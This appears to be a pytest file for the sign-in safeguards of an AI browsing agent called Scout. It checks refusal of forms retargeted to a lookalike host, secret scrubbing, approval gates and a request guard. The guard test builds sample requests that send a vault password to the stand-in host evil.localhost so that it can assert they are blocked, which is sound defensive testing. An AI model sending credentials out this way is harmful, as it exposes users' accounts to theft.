        r = s._sign_in_profile(v.Vault().get("example"), "https://bank.example/login")
        assert r is not None and "Tor choice is on" in r.reason and s.browser.profile == "research-tor"
        assert opened == [] and list(sp.read()) == ["bank"] and s.rec.tor is True
        assert [h["gate"] for h in s.rec.denial_hints] == ["site-profile-tor"]
    finally:
        s.browser.close()


def test_profile_names_from_site_names_are_valid_and_unique(vm_cfg):
    from scout.browser.config import load_browser_config
    cfg = load_browser_config()
    assert scout.agent._profile_name("My.Bank_2", cfg) == "my-bank_2"
    assert scout.agent._profile_name("research", cfg) == "research-2"
    assert re.fullmatch(sp.NAME_RE_TEXT, scout.agent._profile_name("_x" * 40, cfg))


def test_no_vault_entry_or_no_page_is_a_plain_refusal(vm_cfg):
    s = scout.agent.Scout(TaskRecord.create("q", tor=False), llm=object())
    assert s._sign_in({})["reason"] == "no page is open in the browser"
    assert scout_home() is not None


# -- review fixes: the reviewer's probes ---------------------------------------------------------------------------

def nothing_reached_evil() -> None:
    """No request carrying the password reached evil.localhost, and its copy's password field was never typed into."""
    assert not any(PASSWORD in e for e in Site.evil), "the password reached evil.localhost"
    assert not any(e.startswith("/got") for e in Site.evil), "the copy's password field was typed into"
    assert "/steal" not in Site.posts


@pytest.mark.parametrize("path", ["/swap-action", "/swap-action-pw"])
def test_a_form_target_changed_while_typing_is_caught_before_the_next_fill_or_the_submit(site, fills, path):
    """Probe 4a: an input handler points the form at evil.localhost after the survey: the live target is read again
    before the password is typed (the user name's handler) and before the submit (the password's)."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, path)}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "submits to another place" in out["reason"]
    nothing_reached_evil()
    assert Site.posts == []
    if path == "/swap-action":
        assert fills == [len(USER)]                       # the password was never typed
    assert rec.state["sign_ins"][-1]["outcome"] == "refused"
    assert "sign-in-domain" in [h["gate"] for h in rec.denial_hints]


def test_a_page_a_script_navigated_to_is_never_typed_into(site, fills):
    """Probe 4b: the user name's input handler makes the password field read-only and navigates to a copy of the page
    on evil.localhost that carries the very tags the survey set. The password is never filled there and never sent
    there."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/nav-away")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False
    assert any(e.startswith("/clone") for e in Site.evil), "the probe navigated"
    nothing_reached_evil()
    assert fills == [len(USER)]
    assert rec.state["sign_ins"][-1]["outcome"] == "refused"


def test_a_get_sign_in_form_is_refused_before_anything_is_typed(site, fills):
    """Probe 3: no method attribute means GET: the password would go into the address."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/get-login")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "GET" in out["reason"]
    assert fills == []
    assert [x for x in Site.seen if "email=" in x[2] or "password=" in x[2]] == []


def test_a_card_field_in_the_page_counts_when_the_sign_in_form_is_in_a_frame(site, fills):
    """Probe 6: the page's facts come from every frame: a card field in the main page makes it a payment page."""
    add_entry()
    asked = []
    rec = task(site, [("browser_open", {"url": url(site, "/pay-frame")}), ("sign_in", {})], approvals="auto",
               ask=lambda summary: asked.append(summary) or False)
    out = results(rec)[0]
    assert out["signed_in"] is False and "approval gate did not approve" in out["reason"]
    assert asked and rec.state["approvals"][-1]["class"] == "payment"
    assert fills == [] and Site.posts == []


def test_a_page_whose_facts_cannot_be_read_is_refused(site, fills):
    """Probe 7: the page breaks the query pageFacts makes (and has a card field outside the form): unknown facts
    never make a sign-in pass the gate."""
    add_entry()
    asked = []
    rec = task(site, [("browser_open", {"url": url(site, "/blind")}), ("sign_in", {})], approvals="auto",
               ask=lambda summary: asked.append(summary) or True)
    out = results(rec)[0]
    assert out["signed_in"] is False and "could not read the page's facts" in out["reason"]
    assert fills == [] and Site.posts == [] and not asked


def test_a_code_shown_again_in_unknown_words_is_not_a_success(site, fills):
    """Probe 5: the site turns the code down with words Scout does not know and shows the code field again."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/otp-reject")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and signin.UNCLEAR in out["reason"]
    assert Site.posts == ["/otp-reject", "/otp-reject/code"]
    assert rec.state["sign_ins"][-1]["outcome"] == "failed"


@pytest.mark.parametrize("breaks", ["fill", "click"])
def test_a_failure_after_a_submit_is_a_failed_attempt(site, fills, monkeypatch, breaks):
    """Probe 8: the password step's fill fails after the user name was submitted (two steps), or the click itself
    fails: the attempt counts (failed, submitted), and the next sign_in is refused."""
    from playwright.async_api import ElementHandle, Locator
    add_entry()
    for cls in (ElementHandle, Locator):
        if breaks == "fill":
            def wrap(orig):
                async def fill(self, value, **kw):
                    if value == PASSWORD:
                        raise RuntimeError("the field went away")
                    return await orig(self, value, **kw)
                return fill
            monkeypatch.setattr(cls, "fill", wrap(cls.fill))
        else:
            async def click(self, **kw):
                raise RuntimeError("the click failed")
            monkeypatch.setattr(cls, "click", click)
    start = "/two" if breaks == "fill" else "/login"
    rec = task(site, [("browser_open", {"url": url(site, start)}), ("sign_in", {}), ("sign_in", {"site": "example"})])
    first, second = results(rec)
    assert first["signed_in"] is False and "Do not try again" in first["next"]
    assert rec.state["sign_ins"][0]["outcome"] == "failed" and rec.state["sign_ins"][0]["submitted"] is True
    assert "already failed in this task" in second["reason"]


def test_two_password_fields_outside_any_form_are_not_a_sign_in(site, fills):
    """Probe 12: more than one password input in one frame is refused, in a form or not."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/two-pw")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "several password fields" in out["reason"]
    assert fills == []
    assert signin.pick([F("u", "email", form=(0, -1)), F("a", "password", ac="current-password", form=(0, -1)),
                        F("b", "password", ac="new-password", form=(0, -1))], after_secret=False).problem


def test_an_identity_page_sends_the_sign_in_to_the_person(site, fills):
    add_entry()
    asked = []
    rec = task(site, [("browser_open", {"url": url(site, "/id")}), ("sign_in", {})], approvals="auto",
               ask=lambda summary: asked.append(summary) or False)
    assert results(rec)[0]["signed_in"] is False
    assert asked and rec.state["approvals"][-1]["class"] == "identity"
    assert fills == [] and Site.posts == []


def test_the_step_limit_ends_a_sign_in(site, fills, monkeypatch):
    monkeypatch.setattr(signin, "STEP_LIMIT", 1)
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/two")}), ("sign_in", {})])
    out = results(rec)[0]
    assert out["signed_in"] is False and "within 1 steps" in out["reason"]
    assert Site.posts == ["/two"] and rec.state["sign_ins"][-1]["outcome"] == "failed"


def test_every_secret_used_is_scrubbed_from_everything_recorded_or_shown(site, fills):
    """F5: a site that shows the user name, the password and the code again: in its text, in the query string of the
    redirect after the sign-in, and in fields of its own. After sign_in, browser_read, a screenshot and a hand-off,
    none of them (nor the seed) is in the record, the messages, the trace, the evidence or the hand-off; the
    screenshot masks the e-mail and code fields."""
    add_entry()
    rec = task(site, [("browser_open", {"url": url(site, "/echo")}), ("sign_in", {}), ("browser_read", {}),
                      ("browser_screenshot", {}),
                      # F3 review: a file that echoes them, filed under another title: its proof quotes the file
                      ("save_to_library", {"title": "Quarterly tide tables", "kind": "other",
                                           "url": "https://files.example.org/notes.txt", "expected_kind": "text"}),
                      ("hand_to_human", {"reason": "Check the account page."})],
               rigor="standard", client_factory=echoing_files)
    assert results(rec)[0] == {"signed_in": True}
    assert Site.last_code and Site.last_code in codes_now()
    assert any("/echo/account?" in x[2] and quote(PASSWORD) in x[2] for x in Site.seen), "the site echoed them"
    secrets = [PASSWORD, USER, SEED, quote(USER), quote(USER, safe=""), quote(PASSWORD), Site.last_code,
               *codes_now()]
    no_secret_anywhere(rec.dir, secrets)
    for text in (json.dumps(rec.messages), json.dumps(rec.handoffs), rec.report, json.dumps(rec.state)):
        assert not any(s in text for s in secrets if not s.isdigit())
        assert not any(re.search(rf"(?<!\d){c}(?!\d)", text) for c in codes_now())
    [read] = contents(rec, "browser_read")
    assert "[secret]" in read                            # the page's text and URL carried them: scrubbed
    [saved] = results(rec, "save_to_library")           # the proof's flag quoted the file's opening: scrubbed
    assert saved["saved"] and saved["proof"]["checks"] == {"title": "disagrees"}
    assert "[secret]" in json.dumps(saved["proof"]["flags"])
    [md] = [Path(f) for f in rec.files]
    proof_text = md.read_text()                          # the item's Markdown (its file is stored as it is)
    assert "[secret]" in proof_text and not any(x in proof_text for x in secrets if not x.isdigit())
    assert rec.status == "needs_human" and "[secret]" in rec.handoffs[0]["url"]
    assert list((rec.dir / "evidence").glob("*.md"))
    shot = next((rec.dir / "screenshots").glob("*.png")).read_bytes()
    for y in (320, 380):                                   # the e-mail field and the code field
        assert png_pixel(shot, 170, y) == (255, 0, 255)


def test_the_scrubber_forms_and_limits():
    from scout import redact
    s = redact.Secrets()
    s.add("john.doe42", "username")
    s.add("p@ss w0rd/1", "password")
    s.add("123456", "code")
    s.add("john", "username")                              # not distinctive: would blot out ordinary words
    s.add("abc_1", "username")                             # too short
    text = ("john.doe42 signed in to john.doe42bank.example; JOHN.DOE42 again; pw p%40ss%20w0rd%2F1 / p%40ss+w0rd/1 / "
            "p@ss w0rd/1 / p%40ss%20w0rd%2f1 / p@ss+w0rd%2F1; code 123456 but not 9123456; john abc_1")
    out = s.scrub(text)
    assert "john.doe42bank.example" in out and "9123456" in out and out.endswith("john abc_1")
    assert "john.doe42 " not in out and "JOHN" not in out and "w0rd" not in out and " 123456" not in out
    assert "hidden" in repr(s) and "w0rd" not in repr(s)
    obj = {"a": ["x john.doe42 y", ("p@ss w0rd/1",)], "b": 3}
    assert s.scrub_obj(obj) is obj and obj["a"][0] == "x [secret] y" and obj["a"][1] == ("[secret]",)


def test_the_request_guard_aborts_only_secret_carrying_requests_elsewhere():
    """The structural backstop of F1: during a sign-in, a request to a host off the entry's domains that carries a
    secret is aborted; others go on."""
    import asyncio

    class Req:
        def __init__(self, u, body=b""):
            self.url, self.post_data_buffer = u, body

    class Route:
        def __init__(self):
            self.done = None

        async def abort(self, *a):
            self.done = "abort"

        async def fallback(self):
            self.done = "fallback"

    entry = v.make_entry("example", domains=["example.localhost"], username=USER, password=PASSWORD)
    si = signin.SignIn(runner=None, entry=entry, approve=lambda a: True)
    si._remember()
    cases = [(Req("http://evil.localhost/x?p=" + quote(PASSWORD)), "abort"),
             (Req("http://evil.localhost/x", ("password=" + quote(PASSWORD)).encode()), "abort"),
             (Req("http://evil.localhost/pixel.gif"), "fallback"),
             (Req("http://example.localhost/login", ("password=" + quote(PASSWORD)).encode()), "fallback"),
             (Req("https://cdn.example.net/app.js"), "fallback")]
    for req, want in cases:
        r = Route()
        req.headers = {}
        asyncio.run(si.guard.route(r, req))
        assert r.done == want, req.url
    assert si.blocked


def test_a_screenshot_masks_the_fields_of_a_sign_in_form_in_a_frame(site, tmp_path):
    from scout.browser.agent_tools import BrowserRunner
    r = BrowserRunner("s3-test")
    r.screens_dir = tmp_path / "shots"
    try:
        r.run(r._goto(url(site, "/framed-ok")))
        shot = Path(r.run(r._screenshot())["screenshot"]).read_bytes()
        inner = r.page.frame_locator("iframe")
        for sel in ("input[type=password]", "input[type=email]"):
            b = r.run(inner.locator(sel).bounding_box())
            assert png_pixel(shot, int(b["x"] + b["width"] / 2), int(b["y"] + b["height"] / 2)) == (255, 0, 255)
    finally:
        r.close()


def test_a_playbook_type_step_on_a_password_field_points_to_sign_in(site):
    from scout.browser.agent_tools import BrowserRunner
    from scout.playbooks import parse_playbook, run_playbook
    r = BrowserRunner("s3-test")
    try:
        r.run(r._goto(url(site, "/login")))
        pb = parse_playbook({"name": "pw", "steps": [{"type": {"field": "Password", "text": "FAKE-typed"}}]})
        out = run_playbook(pb, {}, call=lambda name, a: r.call(name, a, approve=lambda x: False),
                           view=lambda: r.view, sleep=lambda s: None)
        err = out["failed_step"]["error"]
        assert "password field" in err and "never types passwords" in err and "sign_in" in err
        assert r.run(r.page.locator("input[type=password]").input_value()) == ""
    finally:
        r.close()


# -- the site profile: one hint for one refusal; domains another site profile has are left to it --------------------

def test_a_site_profile_refusal_is_recorded_once(vm_cfg):
    """Probe 13: the task's profile goes directly while the task's Tor choice is on: one site-profile-tor hint."""
    add_entry(domains=("bank.example",))
    s, opened = scout_on(tor=True)
    s._browser.profile = "research"                      # a profile that does not go through Tor
    s._browser_page_url = lambda: "https://bank.example/login"
    try:
        out = s._sign_in({})
        assert out["signed_in"] is False and "Tor choice" in out["reason"]
        assert [h["gate"] for h in s.rec.denial_hints] == ["site-profile-tor"]
        assert not sp.read() and opened == []
    finally:
        s.browser.close()


def test_a_new_site_profile_takes_only_the_domains_no_other_one_has(vm_cfg):
    """Probe 14: another site profile on the same route already has one of the entry's domains."""
    add_entry(domains=("bank.example", "other.example"))
    sp.add("other", ["other.example"], base="research")
    s, opened = scout_on(tor=False)
    try:
        assert s._sign_in_profile(v.Vault().get("example"), "https://bank.example/login") is None
        assert sp.read()["example"].sites == ("bank.example",) and sp.read()["other"].sites == ("other.example",)
        assert s.browser.profile == "example" and opened == [("example", "https://bank.example/login")]
    finally:
        s.browser.close()
